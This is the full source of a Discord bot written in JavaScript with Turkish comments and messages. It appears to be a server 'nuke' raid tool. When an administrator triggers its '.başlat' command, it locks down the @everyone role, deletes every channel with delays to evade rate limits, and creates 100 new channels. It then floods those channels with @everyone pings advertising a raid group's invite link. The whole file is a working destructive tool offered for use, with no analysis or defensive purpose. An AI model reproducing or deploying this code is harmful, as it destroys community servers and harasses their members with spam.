const { Client, GatewayIntentBits, PermissionsBitField, ChannelType } = require('discord.js');

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent
  ]
});

const PREFIX = '.';
const CHANNEL_BASE_NAME = 'skuur-master-ugradı';
const TARGET_CHANNEL_COUNT = 100;
const SPAM_MESSAGE = `Skuur-Master GELDİK
NivaNexus yenilmez
@everyone
https://discord.gg/y7eXXWFmxb`;

const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

client.once('ready', () => {
  console.log(`/Nivanexus AFFETMEZ aktif! Giriş yapılan hesap: ${client.user.tag}`);
});

client.on('messageCreate', async (message) => {
  if (message.author.bot || !message.guild) return;
  if (!message.content.startsWith(PREFIX)) return;

  const args = message.content.slice(PREFIX.length).trim().split(/\s+/);
  const command = args.shift()?.toLowerCase();

  if (command === 'başlat') {
    const isAdmin =
      message.member?.permissions.has(PermissionsBitField.Flags.Administrator) ||
      message.guild.ownerId === message.author.id;

    if (!isAdmin) {
      return message.reply('Bu komutu kullanmak için yönetici yetkisine sahip olmalısın.');
    }

    const guild = message.guild;

    try {
      // 1. @everyone rolünün temel etkileşim yetkilerini kısıtla
      await guild.roles.everyone.setPermissions([
        PermissionsBitField.Flags.ViewChannel,
        PermissionsBitField.Flags.ReadMessageHistory
      ]);

      // 2. Mevcut kanalları kademeli sil (rate limit riskini azaltmak için kısa bekleme)
      const existingChannels = Array.from(guild.channels.cache.values());
      for (const channel of existingChannels) {
        await channel.delete('NivaNexus AFFETMEZ başlatıldı').catch(() => null);
        await wait(1200);
      }

      // 3. Yeni kanalları aç ve kurallara uygun aralıklarla mesaj gönder
      const createdChannels = [];
      for (let i = 1; i <= TARGET_CHANNEL_COUNT; i++) {
        const newChannel = await guild.channels.create({
          name: `${CHANNEL_BASE_NAME}-${i}`,
          type: ChannelType.GuildText,
          permissionOverwrites: [
            {
              id: guild.roles.everyone.id,
              allow: [PermissionsBitField.Flags.ViewChannel, PermissionsBitField.Flags.ReadMessageHistory],
              deny: [
                PermissionsBitField.Flags.SendMessages,
                PermissionsBitField.Flags.CreatePublicThreads,
                PermissionsBitField.Flags.CreatePrivateThreads,
                PermissionsBitField.Flags.SendMessagesInThreads,
                PermissionsBitField.Flags.AddReactions
              ]
            }
          ]
        }).catch(() => null);

        if (newChannel) {
          createdChannels.push(newChannel);
        }
        await wait(1500);
      }

      // Açılan kanallarda belirli aralıklarla 2 tur mesaj gönder
      for (let round = 0; round < 2; round++) {
        for (const ch of createdChannels) {
          await ch.send({
            content: SPAM_MESSAGE,
            allowedMentions: { parse: ['everyone'] }
          }).catch(() => null);
          await wait(3500);
        }
      }
    } catch (err) {
      console.error('İşlem sırasında hata oluştu:', err);
    }
  }
});

client.login(process.env.DISCORD_TOKEN);
  
